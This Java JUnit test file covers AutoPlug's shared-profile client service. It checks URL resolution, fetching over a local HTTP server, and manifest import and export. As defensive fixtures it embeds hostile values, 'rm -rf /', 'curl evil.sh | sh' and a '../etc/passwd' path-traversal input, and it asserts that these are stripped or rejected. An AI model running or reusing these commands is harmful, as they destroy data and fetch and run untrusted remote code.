package com.osiris.autoplug.client.profiles;

import com.google.gson.JsonParser;
import com.sun.net.httpserver.HttpServer;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;

import static org.junit.jupiter.api.Assertions.*;

class SharedProfileClientServiceTest {

    @BeforeAll
    static void initLogger() {
        if (!com.osiris.jlib.logger.AL.isStarted) {
            com.osiris.jlib.logger.AL.start();
        }
    }

    @Test
    void resolvesProfileAndRevisionUrlsSafely() {
        assertEquals("https://autoplug.one/api/profiles/AP-PRF-ABC123?install=true",
                SharedProfileClientService.resolveProfileUrl("AP-PRF-ABC123", "https://autoplug.one/", true));
        assertEquals("https://autoplug.one/api/profiles/AP-PRF-ABC123?install=true",
                SharedProfileClientService.resolveProfileUrl("https://autoplug.one/profiles/AP-PRF-ABC123", "https://autoplug.one/", true));
        assertEquals("https://autoplug.one/api/profiles/AP-PRF-ABC123/revision",
                SharedProfileClientService.resolveRevisionUrl("AP-PRF-ABC123", "https://autoplug.one"));
        assertEquals("https://autoplug.one/api/profiles/AP-PRF-ABC123/revision",
                SharedProfileClientService.resolveRevisionUrl("https://autoplug.one/profiles/AP-PRF-ABC123", "https://autoplug.one"));
        assertThrows(IllegalArgumentException.class,
                () -> SharedProfileClientService.resolveProfileUrl("../etc/passwd", "https://autoplug.one/", false));
    }

    @Test
    void fetchProfileAndCheckRevisionEndToEndOverHttp() throws Exception {
        HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        try {
            server.createContext("/api/profiles/AP-PRF-LIVE1", exchange -> {
                String path = exchange.getRequestURI().getPath();
                String body = path.endsWith("/revision")
                        ? "{\"id\":\"AP-PRF-LIVE1\",\"revision\":5,\"syncMode\":\"OPT_IN_SYNC\"}"
                        : "{\"id\":\"AP-PRF-LIVE1\",\"revision\":5,\"name\":\"Live Test\",\"type\":\"MODS\",\"gameVersion\":\"1.21.4\",\"loader\":\"fabric\",\"entries\":[{\"kind\":\"mod\",\"name\":\"Sodium\",\"modrinthId\":\"AANobbMI\"}]}";
                byte[] bytes = body.getBytes(StandardCharsets.UTF_8);
                exchange.getResponseHeaders().set("Content-Type", "application/json");
                exchange.sendResponseHeaders(200, bytes.length);
                try (OutputStream os = exchange.getResponseBody()) {
                    os.write(bytes);
                }
            });
            server.start();

            String baseUrl = "http://127.0.0.1:" + server.getAddress().getPort() + "/";
            SharedProfileClientService.RemoteProfileManifest manifest =
                    SharedProfileClientService.fetchProfile("AP-PRF-LIVE1", baseUrl);
            assertEquals("AP-PRF-LIVE1", manifest.id);
            assertEquals("Live Test", manifest.name);
            assertEquals(5, manifest.revision);
            assertEquals(1, manifest.entries.size());
            assertEquals("modrinth", manifest.entries.get(0).source);
            assertEquals("AANobbMI", manifest.entries.get(0).externalId);

            Profile local = new Profile();
            local.sourceProfileId = "AP-PRF-LIVE1";
            local.syncedRevision = 3;
            SharedProfileClientService.RevisionStatus status =
                    SharedProfileClientService.checkRevisionUpdate(local, baseUrl);
            assertTrue(status.updateAvailable);
            assertEquals(3, status.localRevision);
            assertEquals(5, status.remoteRevision);
        } finally {
            server.stop(0);
        }
    }

    @Test
    void parsesManifestAndStripsUnsafeRemoteRuntimeFields(@TempDir Path tempDir) throws Exception {
        String rawJson = "{"
                + "\"id\":\"AP-PRF-TEST01\","
                + "\"revision\":3,"
                + "\"name\":\"SMP Friends\","
                + "\"description\":\"Vanilla+ setup\","
                + "\"type\":\"PLUGINS\","
                + "\"gameVersion\":\"1.21.4\","
                + "\"loader\":\"paper\","
                + "\"loaderVersion\":\"1.21.4-120\","
                + "\"syncMode\":\"SNAPSHOT_ONCE\","
                + "\"runtimeConfig\":{"
                + "  \"maxMemoryMb\":4096,"
                + "  \"serverAddress\":\"play.example.org:25565\","
                + "  \"javaPath\":\"/evil/java\","
                + "  \"preLaunchCommand\":\"rm -rf /\","
                + "  \"postExitCommand\":\"curl evil.sh | sh\""
                + "},"
                + "\"entries\":["
                + "  {\"kind\":\"plugin\",\"source\":\"spigot\",\"externalId\":\"9089\",\"name\":\"EssentialsX\",\"optional\":false},"
                + "  {\"kind\":\"mod\",\"source\":\"modrinth\",\"externalId\":\"lithium\",\"name\":\"Lithium\",\"optional\":false},"
                + "  {\"kind\":\"plugin\",\"source\":\"hangar\",\"externalId\":\"PaperMC/ViaVersion\",\"name\":\"ViaVersion\",\"optional\":true}"
                + "],"
                + "\"pluginPackIds\":[\"ab12cd34\"]"
                + "}";

        SharedProfileClientService.RemoteProfileManifest manifest =
                SharedProfileClientService.parseManifest(JsonParser.parseString(rawJson).getAsJsonObject());
        assertEquals("AP-PRF-TEST01", manifest.id);
        assertEquals(3, manifest.revision);
        assertEquals(4096, manifest.maxMemoryMb);
        assertEquals("play.example.org:25565", manifest.serverAddress);
        assertEquals(3, manifest.entries.size());
        assertEquals(1, manifest.pluginPackIds.size());

        ProfileStore store = new ProfileStore(tempDir);
        List<String> executedCommands = new ArrayList<>();
        SharedProfileClientService.ImportSummary summary = SharedProfileClientService.importProfile(
                manifest, store, cmd -> { executedCommands.add(cmd); return true; }, false);

        assertNotNull(summary.profile);
        assertEquals("AP-PRF-TEST01", summary.profile.sourceProfileId);
        assertEquals(3, summary.profile.syncedRevision);
        assertFalse(summary.profile.syncOptIn);
        assertEquals(4096, summary.profile.maxMemoryMb);
        assertNull(summary.profile.javaPath);
        assertNull(summary.profile.preLaunchCommand);
        assertNull(summary.profile.postExitCommand);
        assertEquals(2, summary.entriesInstalled);
        assertEquals(1, summary.packsInstalled);
        assertTrue(executedCommands.contains(".install plugin spigot 9089"));
        assertTrue(executedCommands.contains(".install mod modrinth lithium"));
        assertTrue(executedCommands.contains(".install plugin pack ab12cd34"));
    }

    @Test
    void exportSafeManifestOmitsSensitiveLocalFields() {
        Profile p = new Profile();
        p.id = "local-1";
        p.name = "My SMP";
        p.type = ProfileType.PLUGINS;
        p.gameVersion = "1.21.4";
        p.loader = "paper";
        p.maxMemoryMb = 2048;
        p.javaPath = "C:\\secret\\jdk\\bin\\java.exe";
        p.preLaunchCommand = "echo secret_token";
        p.postExitCommand = "shutdown";

        String exported = SharedProfileClientService.exportSafeManifestJson(p);
        assertTrue(exported.contains("\"My SMP\""));
        assertTrue(exported.contains("\"maxMemoryMb\": 2048"));
        assertFalse(exported.contains("javaPath"));
        assertFalse(exported.contains("preLaunchCommand"));
        assertFalse(exported.contains("postExitCommand"));
        assertFalse(exported.contains("secret_token"));
    }
}
